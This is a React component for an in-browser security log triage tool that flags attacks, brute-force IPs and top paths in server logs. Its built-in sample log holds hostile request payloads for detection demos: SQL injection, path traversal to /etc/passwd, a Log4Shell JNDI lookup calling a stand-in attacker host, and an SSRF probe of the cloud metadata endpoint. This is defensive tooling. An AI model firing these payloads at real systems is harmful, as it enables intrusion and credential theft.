import React, { useEffect, useMemo, useState } from 'react';
import { analyzeSecurityLogs } from '../../utils/logAnalyzer';
import { useFileDrop } from '../../context/FileDropContext';
import {
  ClearAction,
  CopyButton,
  DownloadButton,
  FieldLabel,
  InlineAlert,
  MetricTile,
  StatusBadge,
} from '../ui/WorkbenchUI';

const SAMPLE_LOGS = `198.51.100.14 - - [19/Dec/2026:04:12:01 +0000] "GET /login HTTP/1.1" 200 1842 "-" "Mozilla/5.0"
203.0.113.88 - - [19/Dec/2026:04:12:05 +0000] "GET /.env HTTP/1.1" 404 153 "-" "sqlmap/1.7"
203.0.113.88 - - [19/Dec/2026:04:12:06 +0000] "GET /wp-config.php HTTP/1.1" 404 153 "-" "sqlmap/1.7"
203.0.113.88 - - [19/Dec/2026:04:12:07 +0000] "GET /search?q=1'+UNION+SELECT+1,2,3-- HTTP/1.1" 403 210 "-" "sqlmap/1.7"
203.0.113.88 - - [19/Dec/2026:04:12:09 +0000] "GET /files?name=../../../../etc/passwd HTTP/1.1" 403 210 "-" "nikto/2.5"
203.0.113.88 - - [19/Dec/2026:04:12:10 +0000] "GET /api?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil.test%2Fa%7D HTTP/1.1" 400 120 "-" "curl/8.4"
192.0.2.55 - - [19/Dec/2026:04:12:15 +0000] "GET /proxy?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1" 403 190 "-" "python-requests/2.31"
198.51.100.14 - - [19/Dec/2026:04:12:20 +0000] "GET /assets/app.js HTTP/1.1" 200 48201 "-" "Mozilla/5.0"`;

export const LogAnalyzer: React.FC = () => {
  const { consumeForTool } = useFileDrop();
  const [rawLogs, setRawLogs] = useState(SAMPLE_LOGS);

  useEffect(() => {
    const dropped = consumeForTool('log-analyzer');
    if (!dropped) return;
    if (dropped.text !== undefined) {
      setRawLogs(dropped.text);
    } else if (dropped.file && dropped.file.size <= 5 * 1024 * 1024) {
      dropped.file.text().then((t) => setRawLogs(t)).catch(() => {});
    }
  }, [consumeForTool]);

  const summary = useMemo(() => analyzeSecurityLogs(rawLogs), [rawLogs]);

  const handleFileUpload = (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (!file) return;
    if (file.size > 5 * 1024 * 1024) return;
    const reader = new FileReader();
    reader.onload = () => {
      if (typeof reader.result === 'string') setRawLogs(reader.result);
    };
    reader.readAsText(file);
  };

  return (
    <div className="space-y-6">
      <div className="flex flex-wrap items-center justify-between gap-3">
        <div className="flex flex-wrap items-center gap-2">
          <button
            type="button"
            onClick={() => setRawLogs(SAMPLE_LOGS)}
            className="rounded-md border border-strong bg-surface-raised hover:bg-surface-hover px-3 py-1.5 text-xs text-ink cursor-pointer min-h-[34px]"
          >
            Load attack log sample
          </button>
          <label className="rounded-md border border-hairline bg-surface-inset hover:bg-surface-raised px-3 py-1.5 text-xs text-ink-3 hover:text-ink cursor-pointer min-h-[34px] inline-flex items-center">
            <span>Upload log (≤5 MB)</span>
            <input type="file" accept=".log,.txt,.json,.jsonl" onChange={handleFileUpload} className="sr-only" />
          </label>
        </div>
        <div className="flex flex-wrap items-center gap-2">
          <CopyButton
            text={JSON.stringify(summary, null, 2)}
            label="Copy JSON"
            disabled={!rawLogs.trim()}
          />
          <DownloadButton filename="log-triage-report.json" jsonData={summary} label="Export JSON" />
          <ClearAction onConfirmClear={() => setRawLogs('')} disabled={!rawLogs} />
        </div>
      </div>

      <div className="space-y-1.5">
        <FieldLabel htmlFor="log-analyzer-input">
          Nginx/Apache Combined Logs, JSON Lines, or Syslog
        </FieldLabel>
        <textarea
          id="log-analyzer-input"
          value={rawLogs}
          onChange={(e) => setRawLogs(e.target.value)}
          rows={7}
          spellCheck={false}
          placeholder="Paste server access or auth logs here (processed strictly in browser RAM)…"
          className="w-full rounded-md border border-hairline bg-surface-inset px-3.5 py-2.5 font-mono text-xs text-ink placeholder:text-ink-subtle focus:border-accent focus:outline-none"
        />
      </div>

      <div className="grid grid-cols-2 lg:grid-cols-4 gap-3">
        <MetricTile label="Total Log Lines" value={summary.totalLines} sublabel={`Format: ${summary.format.toUpperCase()}`} />
        <MetricTile
          label="Attack Alerts"
          value={summary.alerts.length}
          tone={summary.alerts.some((a) => a.severity === 'critical') ? 'danger' : summary.alerts.length > 0 ? 'warn' : 'safe'}
        />
        <MetricTile
          label="Brute-Force IPs (≥4 fails)"
          value={summary.bruteForceIps.length}
          tone={summary.bruteForceIps.length > 0 ? 'danger' : 'safe'}
        />
        <MetricTile
          label="4xx / 5xx Responses"
          value={`${summary.statusCounts['4xx']} / ${summary.statusCounts['5xx']}`}
        />
      </div>

      {summary.bruteForceIps.length > 0 && (
        <InlineAlert tone="danger" title="High-error client IPs detected (potential scanning or brute-force)">
          {summary.bruteForceIps.map((b) => `${b.ip} (${b.failedCount} failed/4xx)`).join(' · ')}
        </InlineAlert>
      )}

      {summary.alerts.length > 0 && (
        <div className="rounded-md border border-hairline bg-surface-inset overflow-hidden">
          <div className="px-4 py-2.5 border-b border-hairline bg-surface text-xs font-semibold text-ink">
            Signature Matches ({summary.alerts.length})
          </div>
          <div className="overflow-x-auto max-h-80 overflow-y-auto">
            <table className="w-full text-left text-xs border-collapse">
              <thead>
                <tr className="border-b border-hairline bg-surface-inset font-mono text-[10px] uppercase tracking-wider text-ink-muted">
                  <th className="py-2 px-3">Line</th>
                  <th className="py-2 px-3">Severity</th>
                  <th className="py-2 px-3">Category</th>
                  <th className="py-2 px-3">Client IP</th>
                  <th className="py-2 px-3">Matched Sample</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-hairline">
                {summary.alerts.map((a, idx) => (
                  <tr key={`${a.lineNumber}-${a.category}-${idx}`}>
                    <td className="py-2 px-3 font-mono text-ink-muted tabular-nums">{a.lineNumber}</td>
                    <td className="py-2 px-3">
                      <StatusBadge tone={a.severity === 'critical' || a.severity === 'high' ? 'danger' : 'warn'}>
                        {a.severity}
                      </StatusBadge>
                    </td>
                    <td className="py-2 px-3 text-ink whitespace-nowrap">{a.category}</td>
                    <td className="py-2 px-3 font-mono text-accent-ink whitespace-nowrap">{a.ip}</td>
                    <td className="py-2 px-3 font-mono text-ink-3 break-all">{a.sample}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </div>
      )}

      {summary.topIps.length > 0 && (
        <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
          <div className="rounded-md border border-hairline bg-surface-inset p-4 space-y-2">
            <div className="text-xs font-semibold text-ink">Top Client IPs</div>
            <div className="divide-y divide-hairline text-xs font-mono">
              {summary.topIps.map((item) => (
                <div key={item.ip} className="py-1.5 flex items-center justify-between gap-2">
                  <span className="text-ink-2">{item.ip}</span>
                  <span className="text-ink-muted tabular-nums">{item.count} req · {item.errorCount} err</span>
                </div>
              ))}
            </div>
          </div>

          <div className="rounded-md border border-hairline bg-surface-inset p-4 space-y-2">
            <div className="text-xs font-semibold text-ink">Top Requested Paths</div>
            <div className="divide-y divide-hairline text-xs font-mono">
              {summary.topPaths.map((item) => (
                <div key={item.path} className="py-1.5 flex items-center justify-between gap-2">
                  <span className="text-ink-2 truncate">{item.path}</span>
                  <span className="text-ink-muted tabular-nums shrink-0">{item.count}</span>
                </div>
              ))}
            </div>
          </div>
        </div>
      )}
    </div>
  );
};
